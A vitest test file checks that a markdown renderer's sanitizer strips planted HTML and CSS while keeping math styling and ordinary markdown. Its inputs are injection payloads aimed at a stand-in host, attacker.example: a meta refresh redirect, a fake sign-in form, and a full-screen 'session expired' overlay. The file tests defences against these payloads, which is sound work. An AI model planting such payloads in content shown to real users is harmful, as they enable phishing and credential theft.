import { describe, expect, it } from 'vitest';
import { renderToStaticMarkup } from 'react-dom/server';
import ReactMarkdown from 'react-markdown';
import { REHYPE_PLUGINS, REMARK_PLUGINS } from './document-view';

/** A document's text through the plugins the document explorer renders it with. */
function render(markdown: string): HTMLElement {
  const html = renderToStaticMarkup(
    <ReactMarkdown remarkPlugins={REMARK_PLUGINS} rehypePlugins={REHYPE_PLUGINS}>
      {markdown}
    </ReactMarkdown>,
  );
  const container = document.createElement('div');
  container.innerHTML = html;
  return container;
}

describe('the elements a document may render', () => {
  it.each([
    ['base', '<base href="https://attacker.example/">'],
    ['meta', '<meta http-equiv="refresh" content="0;url=https://attacker.example/">'],
    ['link', '<link rel="stylesheet" href="https://attacker.example/x.css">'],
    ['object', '<object data="https://attacker.example/x"></object>'],
    ['embed', '<embed src="https://attacker.example/x">'],
    ['form', '<form action="https://attacker.example/"><button>Sign in</button></form>'],
    ['svg', '<svg><use href="https://attacker.example/x.svg#a"></use></svg>'],
    ['template', '<template><img src="x"></template>'],
  ])('leaves out a planted <%s>', (tag, html) => {
    const page = render(`Before.\n\n${html}\n\nAfter.`);

    expect(page.querySelector(tag)).toBeNull();
    expect(page.textContent).toContain('After.');
  });

  it('keeps the text of an element it leaves out', () => {
    const page = render('<form><button>Sign in</button></form>');

    expect(page.querySelector('form, button')).toBeNull();
    expect(page.textContent).toContain('Sign in');
  });

  it('leaves out what would lay a kept element over the page', () => {
    const page = render(
      [
        '<div id="overlay" class="fixed inset-0 z-50" data-line-start="1" popover',
        'style="position:fixed;inset:0;background:url(https://attacker.example/bg.png);color:red">',
        'Your session expired.</div>',
      ].join(' '),
    );

    const box = page.querySelector('div');
    expect(box?.getAttributeNames().sort()).toEqual(['id', 'style']);
    expect(box?.getAttribute('style')).toBe('color:red');
    // Prefixed, so it cannot stand in for an element of the app's own.
    expect(box?.id).toBe('user-content-overlay');
  });

  it('leaves a link only on an anchor, where the URL check runs', () => {
    const page = render('<math href="https://attacker.example/"><mi>x</mi></math>');

    expect(page.querySelector('math')?.hasAttribute('href')).toBe(false);
  });

  it('keeps the style math sets on itself', () => {
    const page = render('$$\n\\color{red}{x}\n$$');

    expect(page.querySelector('math [style]')?.getAttribute('style')).toContain('color');
  });

  it.each([
    ['a comment', 'color:red/* a; b */'],
    ['an escape', 'posi\\74ion:fixed;color:red'],
  ])('leaves out a style that hides its declarations in %s', (_, declarations) => {
    const page = render(`<span style="${declarations}">Hi</span>`);

    expect(page.querySelector('span')?.hasAttribute('style')).toBe(false);
    expect(page.textContent).toContain('Hi');
  });

  it("keeps math's negative space", () => {
    const page = render('$$\na\\!b\n$$');

    expect(page.querySelector('mrow[style]')?.getAttribute('style')).toMatch(/^margin-left:\s*-[\d.]+em$/);
  });

  it('keeps how math overlaps a symbol: \\mathclap, \\mathllap and \\cancelto', () => {
    const page = render('$$\n\\sum_{\\mathclap{i}} x + a\\mathllap{b} + \\cancelto{0}{x}\n$$');

    const styles = [...page.querySelectorAll('[style]')].map((element) => element.getAttribute('style'));
    expect(styles).toEqual(
      expect.arrayContaining([
        'display:flex;justify-content:center',
        'position:relative',
        'position:absolute;right:0;bottom:0',
        expect.stringContaining('left:0.1em'),
      ]),
    );
  });

  it.each([
    ['outside a pinned math box', '<math><mi style="position:absolute;right:0;bottom:0">x</mi></math>'],
    ['on an element that is not math', '<div style="position:relative">x</div>'],
    [
      'inside a pinned math box, anywhere but its corner',
      '<math><mpadded style="position:relative"><mi style="position:absolute;right:-50em">x</mi></mpadded></math>',
    ],
  ])('leaves out positioning %s', (_, html) => {
    expect(render(html).querySelector('[style*="position:absolute"], div[style]')).toBeNull();
  });

  it.each([
    ['on another element', '<div style="margin-left:-1em">x</div>'],
    ['when it is large', '<math><mrow style="margin-left:-50em"><mi>x</mi></mrow></math>'],
  ])('leaves out a negative margin %s', (_, html) => {
    expect(render(html).querySelector('[style]')).toBeNull();
  });

  it('keeps an input only as GFM renders one: a disabled checkbox', () => {
    const page = render('<input type="checkbox" checked> <input type="text" autofocus>');

    for (const input of page.querySelectorAll('input')) {
      expect([input.type, input.disabled, input.autofocus]).toEqual(['checkbox', true, false]);
    }
  });

  it('keeps an image to its source, alternative text and title', () => {
    const page = render(
      '<img src="https://example.com/a.png" alt="A chart" title="Fig 1" srcset="x 2x" class="fixed">',
    );

    expect(page.querySelector('img')?.getAttributeNames().sort()).toEqual(['alt', 'src', 'title']);
  });

  it('keeps what a document is made of: markdown, tables, raw inline HTML, task lists and math', () => {
    const page = render(
      [
        '# Title',
        '',
        'Text with **bold**, a footnote[^1], H<sub>2</sub>O and x<sup>2</sup>.',
        '',
        '| A | B |',
        '| - | - |',
        '| 1 | 2 |',
        '',
        '- [x] done',
        '',
        '$$\\frac{a}{\\sqrt{b}} + \\sum_{i=1}^{n} x_i^2$$',
        '',
        '[^1]: The note.',
      ].join('\n'),
    );

    for (const tag of ['h1', 'strong', 'sub', 'sup', 'table', 'td', 'li', 'math', 'mfrac', 'msqrt', 'msubsup']) {
      expect(page.querySelector(tag), tag).not.toBeNull();
    }
    expect(page.querySelector('input[type="checkbox"]')).not.toBeNull();
    expect(page.querySelector('section[data-footnotes]')).not.toBeNull();
  });
});
